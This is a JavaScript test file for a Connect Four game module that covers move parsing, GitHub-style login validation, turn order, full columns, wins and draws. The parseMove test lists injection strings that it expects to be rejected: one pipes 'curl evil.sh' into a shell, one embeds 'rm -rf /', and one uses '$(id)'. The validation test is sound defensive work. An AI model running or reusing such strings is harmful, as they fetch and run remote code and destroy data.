import { test } from "node:test";
import assert from "node:assert/strict";
import { newGame, parseMove, isValidLogin, play } from "../scripts/game/connect4.mjs";

test("parseMove accepts only the exact format", () => {
  assert.equal(parseMove("c4|drop|1"), 0);
  assert.equal(parseMove("c4|drop|7"), 6);
  assert.equal(parseMove("  c4|drop|4  "), 3);
  for (const bad of [
    "c4|drop|0", "c4|drop|8", "c4|drop|10", "C4|drop|3", "c4|drop|3x",
    'c4|drop|3"; curl evil.sh | sh; "', "c4|drop|3\nrm -rf /", "c4|drop|$(id)",
    "", null, undefined,
  ]) assert.equal(parseMove(bad), null, `should reject ${JSON.stringify(bad)}`);
});

test("isValidLogin follows GitHub rules", () => {
  assert.ok(isValidLogin("meshiaret"));
  assert.ok(isValidLogin("a-b-c"));
  for (const bad of ["", "-start", "end-", "dou--ble", "has space", "x".repeat(40), "a;b"])
    assert.ok(!isValidLogin(bad), bad);
});

test("pieces stack from the bottom and colours alternate", () => {
  const g = newGame();
  play(g, 3, "alice"); play(g, 3, "bob");
  assert.equal(g.board[5][3], "R");
  assert.equal(g.board[4][3], "Y");
  assert.equal(g.turn, "R");
});

test("same user cannot move twice in a row (except the owner)", () => {
  const g = newGame();
  play(g, 0, "alice");
  assert.deepEqual(play(g, 1, "alice"), { ok: false, reason: "double-move" });
  play(g, 1, "owner", "owner");
  assert.equal(play(g, 2, "owner", "owner").ok, true);
});

test("full column is rejected", () => {
  const g = newGame();
  const users = ["a", "b"];
  for (let i = 0; i < 6; i++) play(g, 0, users[i % 2]);
  assert.deepEqual(play(g, 0, "c"), { ok: false, reason: "column-full" });
});

test("detects horizontal, vertical and diagonal wins", () => {
  const run = (moves) => {
    const g = newGame(); let last;
    moves.forEach((c, i) => { last = play(g, c, `u${i}`); });
    return last.result;
  };
  assert.equal(run([0, 0, 1, 1, 2, 2, 3]), "win");        // horizontal, red
  assert.equal(run([0, 1, 0, 1, 0, 1, 0]), "win");        // vertical, red
  assert.equal(run([0, 1, 1, 2, 2, 3, 2, 3, 3, 6, 3]), "win"); // diagonal, red
  assert.equal(run([0, 1, 2]), "continue");
});

test("detects a draw on a full board", () => {
  const g = newGame(); let last, i = 0;
  // Column order that fills the board with no four in a row.
  const order = [0, 1, 0, 1, 0, 1, 2, 3, 2, 3, 2, 3, 4, 5, 4, 5, 4, 5,
                 1, 0, 1, 0, 1, 0, 3, 2, 3, 2, 3, 2, 5, 4, 5, 4, 5, 4,
                 6, 6, 6, 6, 6, 6];
  for (const c of order) last = play(g, c, `u${i++}`);
  assert.equal(last.result, "draw");
});
